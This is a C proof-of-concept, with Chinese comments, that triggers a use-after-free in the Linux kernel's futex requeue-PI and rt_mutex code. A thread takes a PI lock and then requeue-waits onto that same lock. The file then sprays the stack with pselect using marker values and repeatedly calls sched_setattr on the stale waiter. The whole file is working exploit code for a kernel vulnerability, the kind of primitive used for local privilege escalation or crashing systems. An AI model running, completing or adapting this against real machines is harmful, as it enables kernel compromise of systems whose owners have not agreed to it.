/* uaf_test.c — 构造 CVE 本体：waiter 持有目标锁，requeue 走 task_blocks_on_rt_mutex 的 -EDEADLK
 * 从而 remove_waiter 清 current(main) 的 pi_blocked_on，而 waiter 的 stale 保留 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <time.h>
#include <sys/syscall.h>
#include <sys/mman.h>
#include <sys/select.h>
#include <linux/futex.h>
#include <pthread.h>

static uint32_t *f_target, *f_wait;
static volatile int w_tid = 0, w_ret = 0, w_done = 0, w_stop = 0;

static long fop(uint32_t *u, int op, uint32_t v, void *to, uint32_t *u2, uint32_t v3) {
  return syscall(__NR_futex, u, op, v, to, u2, v3);
}
static long sattr(int tid, int nice) {
  struct { uint32_t size, policy; uint64_t flags; int32_t nice; uint32_t prio; uint64_t a,b,c,d; } at;
  memset(&at, 0, sizeof at); at.size = sizeof at; at.policy = 3; at.nice = nice;
  return syscall(__NR_sched_setattr, tid, &at, 0);
}

static void *waiter(void *x) {
  (void)x;
  w_tid = (int)syscall(__NR_gettid);
  /* waiter 自己持有目标锁 */
  long lr = fop(f_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  printf("waiter lock target ret=%ld errno=%d tid=%d\n", lr, errno, w_tid);
  /* waiter 再 WAIT_REQUEUE_PI：目标锁 owner == waiter 自己 */
  struct timespec ts; clock_gettime(CLOCK_MONOTONIC, &ts); ts.tv_sec += 2;
  long r = fop(f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &ts, f_target, 0);
  w_ret = (int)r;
  __atomic_store_n(&w_done, 1, __ATOMIC_RELEASE);
  printf("waiter wait ret=%ld errno=%d\n", r, errno);
  /* 返回后 pselect 栈喷 */
  fd_set in, out, ex;
  FD_ZERO(&in); FD_ZERO(&out); FD_ZERO(&ex);
  ((unsigned long*)&in)[0] = 0x4141414141414141UL;
  ((unsigned long*)&ex)[0] = 0x4242424242424242UL;
  ((unsigned long*)&ex)[1] = 0x4343434343434343UL;
  struct timespec tv; tv.tv_sec = 0; tv.tv_nsec = 200000;
  while (!__atomic_load_n(&w_stop, __ATOMIC_RELAXED)) {
    pselect(320, &in, &out, &ex, &tv, NULL);
  }
  return NULL;
}

int main(void) {
  f_target = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
  f_wait = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
  *f_target = 0; *f_wait = 0;
  pthread_t th; pthread_create(&th, NULL, waiter, NULL);
  while (!w_tid) usleep(100);
  usleep(30000);
  long r = fop(f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void*)1, f_target, 0);
  printf("requeue ret=%ld errno=%d\n", r, errno);
  for (int i = 0; i < 500 && !w_done; i++) usleep(1000);
  printf("waiter done=%d ret=%d\n", w_done, w_ret);
  for (int i = 0; i < 6; i++) {
    long s = sattr(w_tid, -5 - i);
    printf("sattr[%d] ret=%ld errno=%d\n", i, s, errno);
    usleep(1000);
  }
  __atomic_store_n(&w_stop, 1, __ATOMIC_RELEASE);
  pthread_join(th, NULL);
  return 0;
}
